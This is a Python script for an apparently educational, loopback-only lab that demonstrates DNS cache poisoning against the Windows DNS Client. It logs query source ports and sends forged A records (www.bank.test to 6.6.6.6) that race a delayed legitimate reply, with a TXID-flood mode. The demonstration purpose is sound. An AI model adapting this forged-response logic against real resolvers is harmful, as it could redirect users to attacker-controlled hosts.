"""
lab_resolver.py  --  The "network" for the contained DNS poisoning lab.

Binds UDP 127.0.0.1:53 and pretends to be the DNS infrastructure your Windows
DNS Client talks to. Two modes:

  observe  (Part 1 of the demo)
      Answers honestly with --real-ip and, most importantly, PRINTS the source
      port of every incoming query. Run reserve_ports.py first and watch the
      query arrive from the single forced port -> proof the port entropy is gone.

  poison   (Part 2 of the demo)
      Models the race between the slow legitimate resolver and a fast off-path
      attacker for --domain:
        * attacker reply  -> --evil-ip, sent immediately
        * legit reply     -> --real-ip, sent after --delay seconds (arrives late,
                             so Windows ignores it: no pending query remains)
      Result: your REAL Windows OS cache now maps --domain to --evil-ip.

  HONESTY NOTE (put this on a slide):
      A real off-path attacker cannot see the TXID and must brute-force it
      (~65k guesses; and Windows aborts after 5 wrong ones -> ~13000
      getaddrinfo calls, ~26 s -- see simulate.py). Here the local emulator
      already received the query, so it KNOWS the TXID. The one-shot strategy
      uses that to make the stage result deterministic. simulate.py reproduces
      the real brute-force cost separately and honestly.

Needs no admin to bind :53 on Windows. Everything stays on loopback.

    python lab_resolver.py --mode observe
    python lab_resolver.py --mode poison --domain www.bank.test --evil-ip 6.6.6.6
    python lab_resolver.py --mode poison --strategy flood   # show Windows' 5-retry abort
"""
import argparse
import socket
import sys
import threading
import time

import dnsmini

try:
    sys.stdout.reconfigure(line_buffering=True)  # live output even when piped
except Exception:
    pass


def ts() -> str:
    return time.strftime("%H:%M:%S") + f".{int((time.time()%1)*1000):03d}"


def run(args):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((args.listen, args.port))
    # Windows: stop a prior ICMP port-unreachable from making the next
    # recvfrom() raise WSAECONNRESET (WinError 10054).
    if hasattr(socket, "SIO_UDP_CONNRESET"):
        try:
            sock.ioctl(socket.SIO_UDP_CONNRESET, 0)
        except OSError:
            pass
    print(f"[*] lab resolver on {args.listen}:{args.port}  mode={args.mode}")
    if args.mode == "poison":
        print(f"[*] target   : {args.domain}")
        print(f"[*] evil IP  : {args.evil_ip}   (attacker)")
        print(f"[*] real IP  : {args.real_ip}   (legit, delayed {args.delay}s)")
        print(f"[*] strategy : {args.strategy}")
    print("[*] waiting for queries...\n")

    while True:
        try:
            data, client = sock.recvfrom(4096)
        except ConnectionResetError:
            # stale ICMP unreachable from an earlier delayed reply; ignore
            continue
        try:
            txid, qname, qtype, _qclass, question = dnsmini.parse_query(data)
        except Exception as e:
            print(f"[!] {ts()} unparsable packet from {client}: {e}")
            continue

        qn = dnsmini.qtype_name(qtype)
        print(f"[>] {ts()} query from {client[0]}:{client[1]}  "
              f"txid=0x{txid:04x} ({txid})  {qname} {qn}")

        # ---- observe mode: answer honestly, highlight the source port ----
        if args.mode == "observe":
            print(f"    ^ SOURCE PORT = {client[1]}  "
                  f"(after reservation this is the one forced port)")
            if qtype == dnsmini.TYPE_A:
                sock.sendto(dnsmini.build_response(txid, question, qtype,
                            ip=args.real_ip, ttl=args.ttl), client)
            else:
                sock.sendto(dnsmini.build_response(txid, question, qtype), client)
            continue

        # ---- poison mode ----
        is_target = (qname.lower() == args.domain.lower() and qtype == dnsmini.TYPE_A)
        if not is_target:
            # keep the system usable: answer everything else honestly
            ip = args.real_ip if qtype == dnsmini.TYPE_A else None
            sock.sendto(dnsmini.build_response(txid, question, qtype,
                        ip=ip, ttl=args.ttl), client)
            continue

        if args.strategy == "oneshot":
            # Attacker wins with a single correct-TXID forged reply.
            evil = dnsmini.build_response(txid, question, qtype,
                                          ip=args.evil_ip, ttl=args.ttl)
            sock.sendto(evil, client)
            print(f"[x] {ts()} ATTACKER -> {client[0]}:{client[1]}  "
                  f"txid=0x{txid:04x}  {qname} A {args.evil_ip}  (forged)")
        else:  # flood: show Windows aborting after 5 wrong TXIDs
            for k in range(1, args.flood_count + 1):
                wrong = (txid + k) & 0xFFFF
                sock.sendto(dnsmini.build_response(wrong, question, qtype,
                            ip=args.evil_ip, ttl=args.ttl), client)
            print(f"[x] {ts()} ATTACKER sent {args.flood_count} WRONG-txid replies "
                  f"-> Windows should abort & retransmit with a new txid")

        # Legit (slow) reply arrives late and is ignored once the cache is set.
        def legit_later(cli, q, qt, tx, name):
            time.sleep(args.delay)
            try:
                sock.sendto(dnsmini.build_response(tx, q, qt, ip=args.real_ip,
                            ttl=args.ttl), cli)
            except OSError:
                pass
            print(f"[.] {ts()} LEGIT    -> {cli[0]}:{cli[1]}  "
                  f"txid=0x{tx:04x}  {name} A {args.real_ip}  (too late)")
        threading.Thread(target=legit_later,
                         args=(client, question, qtype, txid, qname),
                         daemon=True).start()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--mode", choices=["observe", "poison"], default="observe")
    ap.add_argument("--domain", default="www.bank.test")
    ap.add_argument("--real-ip", default="203.0.113.10")   # TEST-NET-3, safe
    ap.add_argument("--evil-ip", default="6.6.6.6")
    ap.add_argument("--delay", type=float, default=2.0,
                    help="seconds the legit reply is delayed (the attack window)")
    ap.add_argument("--strategy", choices=["oneshot", "flood"], default="oneshot")
    ap.add_argument("--flood-count", type=int, default=5)
    ap.add_argument("--ttl", type=int, default=3600)
    args = ap.parse_args()
    try:
        run(args)
    except PermissionError:
        print("[!] Could not bind the port. Another DNS service may own :53, "
              "or try a different --port.")
    except KeyboardInterrupt:
        print("\n[*] stopped.")


if __name__ == "__main__":
    main()
